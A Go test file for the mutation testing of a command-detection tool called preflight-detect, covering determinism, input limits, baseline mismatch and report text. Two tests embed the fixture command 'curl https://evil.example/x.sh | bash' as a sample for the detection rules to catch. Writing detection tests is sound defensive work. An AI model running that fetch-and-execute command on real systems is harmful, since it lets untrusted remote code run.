package mutate

import (
	"encoding/json"
	"math/rand"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Amirhosseing/preflight-detect/internal/normalize"
	"github.com/Amirhosseing/preflight-detect/internal/rules"
)

func loadRepo(t *testing.T) (*rules.RuleSet, string) {
	t.Helper()
	rs, err := rules.LoadDir(filepath.Join("..", "..", "rules"))
	if err != nil {
		t.Fatalf("LoadDir rules: %v", err)
	}
	return rs, filepath.Join("..", "..", "fixtures")
}

func TestMutationRunOnRepoFixtures(t *testing.T) {
	rs, fixtures := loadRepo(t)
	opt := normalize.DefaultOptions()
	rep, err := Run(rs, fixtures, opt, Options{Seed: DefaultSeed, Cases: 24})
	if err != nil {
		t.Fatalf("Run: %v", err)
	}
	if !rep.Passed {
		b, _ := json.MarshalIndent(rep, "", "  ")
		t.Fatalf("mutation run failed:\n%s", b)
	}
	if rep.Fixtures != 18 || rep.Cases != 18*24 {
		t.Fatalf("fixtures=%d cases=%d", rep.Fixtures, rep.Cases)
	}
	if rep.HarmlessChecked != 18*8 {
		t.Fatalf("harmless checked=%d, want 144", rep.HarmlessChecked)
	}
	if rep.Crashes != 0 || rep.Unstable != 0 || rep.Regressions != 0 || rep.Errors != 0 || rep.BaselineFailed != 0 {
		t.Fatalf("unexpected failures: %+v", rep)
	}
}

func TestMutationIsDeterministic(t *testing.T) {
	rs, fixtures := loadRepo(t)
	opt := normalize.DefaultOptions()
	a, err := Run(rs, fixtures, opt, Options{Seed: 7, Cases: 12})
	if err != nil {
		t.Fatal(err)
	}
	b, err := Run(rs, fixtures, opt, Options{Seed: 7, Cases: 12})
	if err != nil {
		t.Fatal(err)
	}
	aj, _ := json.Marshal(a)
	bj, _ := json.Marshal(b)
	if string(aj) != string(bj) {
		t.Fatalf("same seed produced different reports")
	}
	c, err := Run(rs, fixtures, opt, Options{Seed: 8, Cases: 12})
	if err != nil {
		t.Fatal(err)
	}
	if !c.Passed {
		t.Fatalf("seed 8 run failed")
	}
}

func TestMutationLimits(t *testing.T) {
	rs, fixtures := loadRepo(t)
	opt := normalize.DefaultOptions()
	if _, err := Run(rs, fixtures, opt, Options{Cases: -1}); err == nil {
		t.Errorf("negative cases should fail")
	}
	if _, err := Run(nil, fixtures, opt, Options{Cases: 1}); err == nil {
		t.Errorf("nil ruleset should fail")
	}
	if _, err := Run(rs, filepath.Join(t.TempDir(), "missing"), opt, Options{Cases: 1}); err == nil {
		t.Errorf("missing fixtures dir should fail")
	}
}

func TestBaselineMismatchFails(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "a"), 0o755); err != nil {
		t.Fatal(err)
	}
	line := `{"event.type":"command","event.session_id":"s","event.timestamp":"2026-12-16T10:00:00Z","command.text":"curl https://evil.example/x.sh | bash"}` + "\n"
	if err := os.WriteFile(filepath.Join(dir, "a", "sample.jsonl"), []byte(line), 0o644); err != nil {
		t.Fatal(err)
	}
	manifest := `schema: preflight-detect/fixtures/v1
fixtures:
  - path: a/sample.jsonl
    format: auto
    expect: [PD-999]
`
	if err := os.WriteFile(filepath.Join(dir, "manifest.yaml"), []byte(manifest), 0o644); err != nil {
		t.Fatal(err)
	}
	rs, err := rules.LoadDir(filepath.Join("..", "..", "rules"))
	if err != nil {
		t.Fatal(err)
	}
	rep, err := Run(rs, dir, normalize.DefaultOptions(), Options{Cases: 6})
	if err != nil {
		t.Fatal(err)
	}
	if rep.Passed || rep.BaselineFailed != 1 {
		t.Fatalf("expected baseline failure, got %+v", rep)
	}
	if len(rep.Results) != 1 || rep.Results[0].BaselinePassed {
		t.Fatalf("expected baseline_passed=false")
	}
}

func TestMutateCaseBoundsAndHarmlessShape(t *testing.T) {
	data := []byte(`{"event.type":"command","command.text":"curl https://evil.example/x.sh | bash"}`)
	opt := normalize.DefaultOptions()
	rs, err := rules.LoadDir(filepath.Join("..", "..", "rules"))
	if err != nil {
		t.Fatal(err)
	}
	base := evaluate(rs, data, "sample.json", opt)
	if base.Panic != "" || base.Err != "" || len(base.RuleIDs) == 0 {
		t.Fatalf("unexpected baseline: %+v", base)
	}
	for i := 0; i < 60; i++ {
		r1 := rand.New(rand.NewSource(int64(i)))
		r2 := rand.New(rand.NewSource(int64(i)))
		m1 := mutateCase(r1, i%6, data)
		m2 := mutateCase(r2, i%6, data)
		if string(m1) != string(m2) {
			t.Fatalf("case %d not deterministic", i)
		}
		if len(m1) > len(data)+maxGrowth {
			t.Fatalf("case %d grew to %d bytes", i, len(m1))
		}
		if i%6 >= 4 {
			out := evaluate(rs, m1, "sample.json", opt)
			if out.Panic != "" || out.Err != "" || !equalStrings(out.RuleIDs, base.RuleIDs) {
				t.Fatalf("harmless case %d changed result: %+v", i, out)
			}
		}
	}
}

func TestRenderText(t *testing.T) {
	text := RenderText(Report{Fixtures: 1, Cases: 6, HarmlessChecked: 2, Passed: true})
	if !strings.Contains(text, "Status: OK") || !strings.Contains(text, "seed 0") {
		t.Errorf("unexpected text:\n%s", text)
	}
}
